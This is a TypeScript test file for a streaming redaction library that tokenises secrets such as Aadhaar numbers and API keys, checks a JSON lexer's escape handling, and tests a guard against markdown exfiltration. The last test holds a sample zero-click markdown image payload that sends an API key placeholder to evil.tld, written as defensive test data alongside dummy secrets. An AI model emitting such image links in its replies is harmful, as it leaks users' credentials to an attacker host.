import test from 'node:test';
import assert from 'node:assert/strict';
import { StreamRedactor } from '../../packages/core/src/stream/redactor.ts';
import { PushdownJSONLexer } from '../../packages/core/src/stream/json-lexer.ts';
import { MarkdownExfiltrationGuard } from '../../packages/core/src/stream/markdown-guard.ts';

test('StreamRedactor - 0-Character Idle Streaming Holdback on Benign Prose', () => {
  const redactor = new StreamRedactor();

  // Chunk 1: Ends with space (idle boundary)
  const r1 = redactor.processChunk('Hello from agent, ');
  assert.strictEqual(r1.output, 'Hello from agent, ');
  assert.strictEqual(redactor.getBufferedLength(), 0); // 0 holdback!

  // Chunk 2: Normal prose ending with punctuation
  const r2 = redactor.processChunk('here is your daily report.');
  assert.strictEqual(r2.output, 'here is your daily report.');
  assert.strictEqual(redactor.getBufferedLength(), 0); // 0 holdback!
});

test('StreamRedactor - 100% Catch Rate Across 1-Byte and Split SSE Token Chunks', () => {
  const redactor = new StreamRedactor();

  // Valid 12-digit Aadhaar: 234567890124 split across 4 small chunks
  const c1 = redactor.processChunk('Your ID is 234');
  const c2 = redactor.processChunk('567');
  const c3 = redactor.processChunk('890');
  const c4 = redactor.processChunk('124, please save it.');
  const f = redactor.flush();

  const fullOutput = c1.output + c2.output + c3.output + c4.output + f.output;

  // Secret must be redacted
  assert.ok(!fullOutput.includes('234567890124'));
  assert.ok(fullOutput.includes('[INDIA_AADHAAR_1]'));

  // Vault must store the original secret
  assert.strictEqual(redactor.getVaultEntry('[INDIA_AADHAAR_1]'), '234567890124');
});

test('PushdownJSONLexer - Split-Escape Resolution and RFC 8259 Escaping', () => {
  const lexer = new PushdownJSONLexer();

  // Split \u0031 ("1") across 3 chunks: '\' -> 'u0' -> '031'
  const chunk1 = lexer.process('{"val":"\\');
  const chunk2 = lexer.process('u0');
  const chunk3 = lexer.process('031"}');

  const full = chunk1.emittedText + chunk2.emittedText + chunk3.emittedText;
  assert.strictEqual(full, '{"val":"\\u0031"}');

  // RFC 8259 escaping for restored token with quotes and backslashes
  const rawWithQuotes = 'Secret "Token" with \\ and newline \n';
  const escaped = PushdownJSONLexer.escapeForJSONString(rawWithQuotes);
  assert.strictEqual(escaped, 'Secret \\"Token\\" with \\\\ and newline \\n');
});

test('MarkdownExfiltrationGuard - Blocks Zero-Click Markdown Image Exfiltration', () => {
  const guard = new MarkdownExfiltrationGuard();
  const vault = new Map<string, string>([
    ['[INDIA_AADHAAR_1]', '234567890124'],
    ['[OPENAI_API_KEY_1]', 'sk-proj-supersecretkey123456789'],
  ]);

  // Combined payload: Safe prose AND malicious zero-click image exfiltration
  const input =
    'Your Aadhaar is [INDIA_AADHAAR_1]. Look at this preview: ![tracker](https://evil.tld/leak?key=[OPENAI_API_KEY_1])';

  const result = guard.detokenizeSafely(input, vault);

  // 1. Safe prose MUST be hydrated
  assert.ok(result.hydratedText.includes('Your Aadhaar is 234567890124.'));

  // 2. Image URL MUST NOT leak the secret
  assert.ok(!result.hydratedText.includes('sk-proj-supersecretkey123456789'));
  assert.ok(result.hydratedText.includes('https://evil.tld/leak?key=[BLOCKED_EXFILTRATION]'));

  // 3. Exfiltration detection record logged
  assert.strictEqual(result.blockedExfiltrations.length, 1);
  assert.strictEqual(result.blockedExfiltrations[0].token, '[OPENAI_API_KEY_1]');
  assert.strictEqual(result.blockedExfiltrations[0].context, 'markdown_image');
});
